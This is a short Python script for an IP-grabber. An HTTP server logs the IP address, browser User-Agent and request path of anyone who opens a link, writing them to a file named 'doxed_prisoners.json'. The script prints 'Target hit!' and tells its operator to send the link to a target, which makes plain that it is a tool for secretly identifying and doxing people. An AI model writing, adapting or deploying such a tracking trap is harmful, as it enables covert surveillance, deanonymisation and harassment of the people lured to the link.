import socket
import threading
import json
from http.server import HTTPServer, SimpleHTTPRequestHandler
from urllib.parse import urlparse

HOST = '0.0.0.0'
PORT = 8080
LOG_FILE = 'doxed_prisoners.json'

class Handler(SimpleHTTPRequestHandler):
    def do_GET(self):
        parsed_path = urlparse(self.path)
        client_ip = self.client_address[0]
        
        # Log the data
        log_entry = {
            "ip": client_ip,
            "user_agent": self.headers.get('User-Agent', 'Unknown'),
            "path": self.path
        }
        
        with open(LOG_FILE, 'a') as f:
            f.write(json.dumps(log_entry) + '\n')
            
        print(f"[+] Target hit! IP: {client_ip}")
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"<h1>Admin Connected</h1>")

def run_server():
    server = HTTPServer((HOST, PORT), Handler)
    print(f"[*] Logger active on port {PORT}")
    print(f"[!] Send this link to your target:")
    print(f"    http://YOUR_EXTERNAL_IP:{PORT}")
    server.serve_forever()

if __name__ == "__main__":
    run_server()